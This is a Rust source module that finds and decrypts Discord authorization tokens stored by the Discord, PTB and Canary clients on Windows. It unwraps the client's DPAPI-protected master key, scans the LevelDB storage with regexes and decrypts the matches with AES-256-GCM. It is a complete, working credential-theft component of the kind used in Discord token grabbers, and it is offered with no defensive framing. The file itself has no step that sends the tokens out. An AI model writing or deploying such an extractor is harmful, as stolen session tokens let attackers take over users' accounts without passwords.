//! Token extraction module
//!
//! Extracts Discord authorization tokens from Discord, Discord PTB, and Discord Canary.

use crate::dpapi;
use aes_gcm::{
    aead::{Aead, KeyInit},
    Aes256Gcm, Nonce,
};
use anyhow::{Context, Result};
use base64::{engine::general_purpose, Engine as _};
use regex::Regex;
use std::env;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::OnceLock;

/// Information about an extracted token
#[derive(Debug, Clone)]
pub struct TokenInfo {
    /// The raw token string
    pub token: String,
    /// The client application name where the token was extracted from
    pub source: String,
}

/// Discord client application metadata
struct DiscordClient {
    name: &'static str,
    folder: &'static str,
}

/// Extractor for scanning and decrypting Discord tokens
pub struct TokenExtractor {
    clients: Vec<DiscordClient>,
}

impl TokenExtractor {
    /// Creates a new `TokenExtractor` with default client profiles
    pub fn new() -> Self {
        Self {
            clients: vec![
                DiscordClient {
                    name: "Discord",
                    folder: "Discord",
                },
                DiscordClient {
                    name: "Discord PTB",
                    folder: "discordptb",
                },
                DiscordClient {
                    name: "Discord Canary",
                    folder: "discordcanary",
                },
            ],
        }
    }

    /// Extracts tokens from all supported and installed Discord clients
    pub fn extract_all_tokens(&self) -> Result<Vec<TokenInfo>> {
        let mut all_tokens = Vec::new();
        let appdata = env::var("APPDATA").context("APPDATA environment variable not found")?;

        for client in &self.clients {
            let client_path = PathBuf::from(&appdata).join(client.folder);

            if !client_path.exists() {
                println!("⏭️  {} is not installed.", client.name);
                continue;
            }

            println!("🔍 Scanning {}...", client.name);

            match self.extract_tokens_from_client(&client_path, client.name) {
                Ok(tokens) => {
                    println!("   → Found {} token(s)", tokens.len());
                    all_tokens.extend(tokens);
                }
                Err(e) => {
                    println!("   ⚠️  Error extracting from {}: {}", client.name, e);
                }
            }
        }

        Ok(all_tokens)
    }

    /// Extracts tokens from a specific Discord client's storage directory
    fn extract_tokens_from_client(
        &self,
        client_path: &Path,
        client_name: &str,
    ) -> Result<Vec<TokenInfo>> {
        let mut tokens = Vec::new();

        // Retrieve and decrypt the master key from Local State
        let master_key = self.get_master_key(client_path)?;

        // Locate and search LevelDB files
        let leveldb_path = client_path.join("Local Storage").join("leveldb");
        if !leveldb_path.exists() {
            anyhow::bail!("LevelDB database directory not found");
        }

        let encrypted_tokens = self.find_encrypted_tokens(&leveldb_path)?;

        // Decrypt matches using the master key
        for encrypted_token in encrypted_tokens {
            match self.decrypt_token(&encrypted_token, &master_key) {
                Ok(token) => {
                    // Simple structural validation: Discord tokens consist of 3 parts separated by dots, >= 50 chars
                    if token.split('.').count() >= 2 && token.len() > 50 {
                        tokens.push(TokenInfo {
                            token,
                            source: client_name.to_string(),
                        });
                    }
                }
                Err(_) => {
                    // Ignore decryption failures as the scanner may pick up false positive matches
                }
            }
        }

        // Deduplicate tokens
        tokens.dedup_by(|a, b| a.token == b.token);

        Ok(tokens)
    }

    /// Extracts and decrypts the DPAPI-encrypted master key from Local State
    fn get_master_key(&self, client_path: &Path) -> Result<Vec<u8>> {
        let local_state_path = client_path.join("Local State");
        let content =
            fs::read_to_string(&local_state_path).context("Failed to read Local State file")?;

        let json: serde_json::Value =
            serde_json::from_str(&content).context("Failed to parse Local State JSON")?;

        // Retrieve encrypted_key from os_crypt object
        let encrypted_key_b64 = json
            .get("os_crypt")
            .and_then(|v| v.get("encrypted_key"))
            .and_then(|v| v.as_str())
            .context("encrypted_key not found in Local State")?;

        // Decode Base64 encoded key
        let encrypted_key = general_purpose::STANDARD
            .decode(encrypted_key_b64)
            .context("Failed to decode base64 encrypted_key")?;

        // Chromium prefix check: Verify it starts with "DPAPI" (5 bytes)
        if encrypted_key.len() < 5 || &encrypted_key[..5] != b"DPAPI" {
            anyhow::bail!("Invalid encrypted_key format (missing DPAPI prefix)");
        }
        let encrypted_key = &encrypted_key[5..];

        // Decrypt DPAPI payload
        let master_key = dpapi::decrypt_dpapi(encrypted_key)
            .context("Failed to decrypt master key with Windows DPAPI")?;

        Ok(master_key)
    }

    /// Scans LevelDB files for encrypted token patterns
    /// Copies active files to a temp directory first to prevent access locks
    fn find_encrypted_tokens(&self, leveldb_path: &Path) -> Result<Vec<String>> {
        let mut encrypted_tokens = Vec::new();

        // Create temporary directory for copying database files safely
        let temp_dir =
            env::temp_dir().join(format!("discord_token_extractor_{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&temp_dir).context("Failed to create temporary directory")?;

        // Copy .ldb and .log files to process them offline
        for extension in ["ldb", "log"] {
            let pattern = leveldb_path
                .join(format!("*.{}", extension))
                .to_string_lossy()
                .to_string();

            for entry in glob::glob(&pattern).into_iter().flatten().flatten() {
                if let Some(file_name) = entry.file_name() {
                    let dest_path = temp_dir.join(file_name);

                    // Attempt to copy the file. If copying fails due to strict locks, try fallback direct read.
                    if fs::copy(&entry, &dest_path).is_err() {
                        let _ = Self::scan_file(&entry, &mut encrypted_tokens);
                    } else {
                        let _ = Self::scan_file(&dest_path, &mut encrypted_tokens);
                    }
                }
            }
        }

        // Cleanup temporary directory (errors are non-fatal)
        let _ = fs::remove_dir_all(&temp_dir);

        // Sort and deduplicate matches
        encrypted_tokens.sort();
        encrypted_tokens.dedup();

        Ok(encrypted_tokens)
    }

    /// Scans a file's binary content for token signatures using regex matching
    fn scan_file(file_path: &Path, tokens: &mut Vec<String>) -> Result<()> {
        static ENCRYPTED_REGEX: OnceLock<Regex> = OnceLock::new();
        static PLAIN_REGEX: OnceLock<Regex> = OnceLock::new();

        let encrypted_regex = ENCRYPTED_REGEX.get_or_init(|| {
            Regex::new(r"dQw4w9WgXcQ:[A-Za-z0-9+/=]{50,}").expect("Invalid static regex pattern")
        });
        let plain_regex = PLAIN_REGEX.get_or_init(|| {
            Regex::new(r#"[\w-]{24,}\.[\w-]{6}\.[\w-]{27,}"#).expect("Invalid static regex pattern")
        });

        if let Ok(content) = fs::read(file_path) {
            // Read binary safely as lossy UTF-8
            let content_str = String::from_utf8_lossy(&content);

            // Search for encrypted tokens starting with Chromium signature prefix: dQw4w9WgXcQ:
            for mat in encrypted_regex.find_iter(&content_str) {
                tokens.push(mat.as_str().to_string());
            }

            // Search for plain text legacy/fallback tokens
            for mat in plain_regex.find_iter(&content_str) {
                let token = mat.as_str().to_string();
                if !token.starts_with("dQw4w9WgXcQ:") {
                    tokens.push(format!("PLAIN:{}", token));
                }
            }
        }
        Ok(())
    }

    /// Decrypts a token match using AES-256-GCM and the decrypted master key
    fn decrypt_token(&self, encrypted_token: &str, master_key: &[u8]) -> Result<String> {
        // Return plain tokens immediately
        if let Some(plain_token) = encrypted_token.strip_prefix("PLAIN:") {
            return Ok(plain_token.to_string());
        }

        // Strip prefix "dQw4w9WgXcQ:" and base64-decode the rest
        let token_b64 = encrypted_token
            .strip_prefix("dQw4w9WgXcQ:")
            .context("Invalid encrypted token prefix")?;

        let token_data = general_purpose::STANDARD
            .decode(token_b64)
            .context("Failed to base64-decode token data")?;

        // Minimum bounds check: IV(12) + ciphertext + GCM Tag(16)
        if token_data.len() < 12 + 16 {
            anyhow::bail!("Token raw bytes too short");
        }

        // Check for "v10" header used by Chromium-based clients
        let (iv_start, iv_len) = if token_data.starts_with(b"v10") {
            (3, 12)
        } else {
            (0, 12)
        };

        if token_data.len() < iv_start + iv_len + 16 {
            anyhow::bail!("Token raw payload length mismatch");
        }

        // Split IV and ciphertext
        let iv = &token_data[iv_start..iv_start + iv_len];
        let ciphertext = &token_data[iv_start + iv_len..];

        // Decrypt using AES-256-GCM
        let cipher = Aes256Gcm::new_from_slice(master_key)
            .map_err(|e| anyhow::anyhow!("Failed to initialize GCM cipher: {}", e))?;
        let nonce = Nonce::from_slice(iv);

        let decrypted = cipher
            .decrypt(nonce, ciphertext)
            .map_err(|e| anyhow::anyhow!("AES-GCM decryption failed: {:?}", e))?;

        let token = String::from_utf8(decrypted).context("Decrypted token is not valid UTF-8")?;

        Ok(token)
    }
}

impl Default for TokenExtractor {
    fn default() -> Self {
        Self::new()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_token_extractor_new() {
        let extractor = TokenExtractor::new();
        assert_eq!(extractor.clients.len(), 3);
    }

    #[test]
    fn test_plain_token_detection() {
        let extractor = TokenExtractor::new();
        let result = extractor.decrypt_token("PLAIN:test.token.here", &[0u8; 32]);
        assert!(result.is_ok());
        assert_eq!(result.unwrap(), "test.token.here");
    }
}
